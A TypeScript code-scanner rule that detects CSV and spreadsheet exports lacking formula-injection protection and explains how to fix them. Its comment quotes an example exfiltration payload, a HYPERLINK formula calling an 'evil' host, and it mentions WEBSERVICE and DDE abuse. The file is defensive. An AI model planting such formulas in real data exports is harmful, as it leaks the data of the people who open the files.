import { defineRule } from "../helpers";

/** CSV / spreadsheet formula injection: when user-supplied data is exported to CSV/XLSX and a cell starts with
 * `= + - @` (or tab/CR), Excel and Google Sheets treat it as a formula. An attacker stores
 * `=HYPERLINK("http://evil/?"&A1)` or a DDE payload in a profile field, and it runs on the machine of whoever
 * opens the export. Neutralise risky cells (prefix a `'`, or the library's `escapeFormulae`). */
const CSV_EXPORT =
  /\.unparse\s*\(|\bjson2csv\b|\bparseAsync\s*\(|new\s+(?:json2csv\.)?Parser\s*\(|\bstringify\s*\([^)]*columns|\b(?:json_to_sheet|aoa_to_sheet|sheet_add_aoa)\s*\(|XLSX\.write|writeFileXLSX|["'`]text\/csv["'`]|["'`]application\/vnd\.ms-excel["'`]/;
const NEUTRALISED =
  /escapeFormulae?\b|formulaEscape|sanitize\w*[Cc]sv|csv\w*[Ss]anit|\^\[\s*=|\[=\\?\+\\?-?@|startsWith\(\s*["'`]=|["'`]'["'`]\s*\+|replace\(\s*\/\^\[/;
const SKIP_FILE = /(?:^|\/)(?:test|tests|__tests__|fixtures?)\/|\.test\.|\.spec\./;

export const sec31CsvInjection = defineRule(
  { id: "SEC-31", pillar: "SECURITY", severity: "HIGH", title: "CSV / Spreadsheet Formula Injection in an Export" },
  (ctx, emit) => {
    for (const file of ctx.files.all) {
      const isPy = file.endsWith(".py");
      if ((!/\.[mc]?[tj]sx?$/.test(file) && !isPy) || SKIP_FILE.test(file)) continue;
      const ci = ctx.getCode(file);
      const src = ci.noComments;
      if (!CSV_EXPORT.test(src) || NEUTRALISED.test(src)) continue;
      const m = CSV_EXPORT.exec(src);
      const at = m?.index ?? 0;
      const line = ci.lineOf(at);
      emit({
        file,
        line,
        evidence: `data exported to CSV/spreadsheet with no formula neutralisation\n${ci.snippet(at, { after: 0 })}`,
        impact:
          "A user who stores a value starting with `=`, `+`, `-` or `@` in a field that lands in this export gets it executed as a formula when someone opens the file in Excel/Sheets — data exfiltration via `=HYPERLINK`/`WEBSERVICE`, or command execution via DDE.",
        agentRemediationPrompt: `In ${file}:${line}, neutralise every cell before writing: prefix a single quote when the value starts with \`= + - @\`, Tab or CR (\`/^[=+\\-@\\t\\r]/\` → \`"'" + v\`), or enable the library guard (papaparse \`{ escapeFormulae: true }\`, json2csv \`escapeFormulae\`). Keep the raw value in JSON exports.`,
      });
    }
  },
);
